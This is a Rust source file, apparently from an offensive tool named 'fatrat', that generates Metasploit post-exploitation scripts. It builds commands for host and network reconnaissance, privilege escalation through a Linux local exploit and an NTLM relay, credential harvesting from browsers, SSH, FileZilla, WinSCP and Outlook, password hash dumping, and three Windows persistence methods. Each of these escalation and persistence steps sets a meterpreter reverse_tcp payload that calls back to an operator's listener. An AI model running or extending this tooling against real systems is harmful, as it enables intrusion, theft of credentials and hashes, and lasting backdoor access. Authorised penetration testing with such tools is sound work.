// The project records module names as verified against rapid7/metasploit-framework master on 2026-12-01.
use super::{Platform, PostOptions, PostScript};
use crate::error::FatratError;

impl PostScript {
    pub const ALL: &'static [Self] = &[
        Self::Sysinfo,
        Self::Recon,
        Self::Network,
        Self::Privesc,
        Self::PrivescLinux,
        Self::PrivescWindows,
        Self::Migrate,
        Self::Credentials,
        Self::Hashdump,
        Self::LinuxRecon,
        Self::PersistTelemetry,
        Self::PersistBits,
        Self::PersistPowershell,
    ];

    pub fn name(self) -> &'static str {
        match self {
            Self::Sysinfo => "sysinfo",
            Self::Recon => "recon",
            Self::Network => "network",
            Self::Privesc => "privesc",
            Self::PrivescLinux => "privesc-linux",
            Self::PrivescWindows => "privesc-windows",
            Self::Migrate => "migrate",
            Self::Credentials => "credentials",
            Self::Hashdump => "hashdump",
            Self::LinuxRecon => "linux-recon",
            Self::PersistTelemetry => "persist-telemetry",
            Self::PersistBits => "persist-bits",
            Self::PersistPowershell => "persist-powershell",
        }
    }

    pub fn platform(self) -> Platform {
        match self {
            Self::Sysinfo | Self::Privesc | Self::Credentials | Self::Hashdump => Platform::Multi,
            Self::LinuxRecon | Self::PrivescLinux => Platform::Linux,
            Self::Recon
            | Self::Network
            | Self::Migrate
            | Self::PrivescWindows
            | Self::PersistTelemetry
            | Self::PersistBits
            | Self::PersistPowershell => Platform::Windows,
        }
    }

    /// Whether the script changes the host (new sessions, scheduled tasks, jobs) instead of only reading it.
    pub fn intrusive(self) -> bool {
        matches!(
            self,
            Self::PrivescLinux
                | Self::PrivescWindows
                | Self::PersistTelemetry
                | Self::PersistBits
                | Self::PersistPowershell
        )
    }

    pub(super) fn lines(self, opts: &PostOptions) -> Result<Vec<String>, FatratError> {
        let s = opts.session.map_or("-1".to_owned(), |id| id.to_string());
        let run = |module: &str| format!("run {module} SESSION={s}");
        let suggester =
            || format!("run post/multi/recon/local_exploit_suggester SESSION={s} Verbose=true");
        // A payload-bearing module is a module `use`, so it runs as a background job and the script continues.
        let payload_module = |module: &str,
                              payload: &str,
                              extra: &[(&str, String)]|
         -> Result<Vec<String>, FatratError> {
            let (lhost, lport) = opts.listener(self)?;
            let mut lines = vec![
                format!("use {module}"),
                format!("set SESSION {s}"),
                format!("set PAYLOAD {payload}"),
                format!("set LHOST {lhost}"),
                format!("set LPORT {lport}"),
            ];
            lines.extend(
                extra
                    .iter()
                    .map(|(key, value)| format!("set {key} {value}")),
            );
            lines.push("run -j".into());
            Ok(lines)
        };
        let mut out = Vec::new();
        let fixed = |out: &mut Vec<String>, lines: &[&str]| {
            out.extend(lines.iter().map(|line| line.replace("{s}", &s)));
        };
        match self {
            Self::Sysinfo => fixed(
                &mut out,
                &[
                    "sysinfo",
                    "getuid",
                    "getpid",
                    "pwd",
                    "run post/multi/gather/env SESSION={s}",
                ],
            ),
            Self::Recon => fixed(
                &mut out,
                &[
                    "sysinfo",
                    "getuid",
                    "run post/windows/gather/checkvm SESSION={s}",
                    "run post/windows/gather/enum_logged_on_users SESSION={s}",
                    "run post/windows/gather/enum_applications SESSION={s}",
                    "run post/windows/gather/enum_chrome SESSION={s}",
                    "run post/windows/gather/enum_shares SESSION={s}",
                    "run post/windows/gather/enum_computers SESSION={s}",
                    "run post/windows/gather/enum_domains SESSION={s}",
                    "run post/windows/gather/enum_devices SESSION={s}",
                    "run post/windows/gather/usb_history SESSION={s}",
                    "run post/windows/gather/dumplinks SESSION={s}",
                    "run post/windows/gather/enum_snmp SESSION={s}",
                    "run post/windows/gather/enum_ie SESSION={s}",
                ],
            ),
            Self::Network => {
                fixed(&mut out, &["netstat", "arp", "route"]);
                out.push(run("post/windows/gather/arp_scanner"));
                out.push(run("post/multi/gather/ping_sweep"));
            }
            Self::Privesc => {
                fixed(&mut out, &["getsystem", "getuid"]);
                out.push(suggester());
            }
            Self::PrivescLinux => {
                fixed(&mut out, &["getuid"]);
                out.push(suggester());
                out.extend(payload_module(
                    "exploit/linux/local/cve_2026_46300_fragnesia",
                    "linux/x64/meterpreter/reverse_tcp",
                    &[],
                )?);
            }
            Self::PrivescWindows => {
                fixed(&mut out, &["getsystem", "getuid"]);
                out.push(suggester());
                let rhosts = opts.rhosts.ok_or_else(|| FatratError::Spec {
                    field: "/rhosts".into(),
                    value: self.name().into(),
                    reason: "privesc-windows needs --rhosts with the domain controller IP".into(),
                })?;
                out.extend(payload_module(
                    "exploit/windows/local/ntlm_relay_2_self",
                    "windows/meterpreter/reverse_tcp",
                    &[("RHOSTS", rhosts.to_string())],
                )?);
            }
            Self::Migrate => {
                out.push(run("post/windows/manage/priv_migrate"));
                fixed(&mut out, &["sysinfo", "getpid", "getuid"]);
            }
            Self::Credentials => {
                for module in [
                    "post/multi/gather/firefox_creds",
                    "post/multi/gather/filezilla_client_cred",
                    "post/multi/gather/ssh_creds",
                    "post/linux/gather/ecryptfs_creds",
                    "post/windows/gather/credentials/credential_collector",
                    "post/windows/gather/credentials/windows_autologin",
                    "post/windows/gather/credentials/winscp",
                    "post/windows/gather/credentials/outlook",
                ] {
                    out.push(run(module));
                }
            }
            Self::Hashdump => {
                fixed(&mut out, &["getsystem"]);
                out.push(run("post/windows/gather/smart_hashdump"));
                out.push(run("post/linux/gather/hashdump"));
            }
            Self::LinuxRecon => {
                fixed(&mut out, &["sysinfo", "getuid"]);
                for module in [
                    "post/linux/gather/checkvm",
                    "post/linux/gather/enum_system",
                    "post/linux/gather/enum_network",
                    "post/linux/gather/enum_configs",
                    "post/multi/gather/env",
                ] {
                    out.push(run(module));
                }
            }
            Self::PersistTelemetry => out.extend(payload_module(
                "exploit/windows/persistence/telemetry",
                "windows/meterpreter/reverse_tcp",
                &[],
            )?),
            Self::PersistBits => out.extend(payload_module(
                "exploit/windows/persistence/bits",
                "windows/meterpreter/reverse_tcp",
                &[],
            )?),
            Self::PersistPowershell => out.extend(payload_module(
                "exploit/windows/persistence/powershell_profile",
                "windows/meterpreter/reverse_tcp",
                &[],
            )?),
        }
        Ok(out)
    }
}
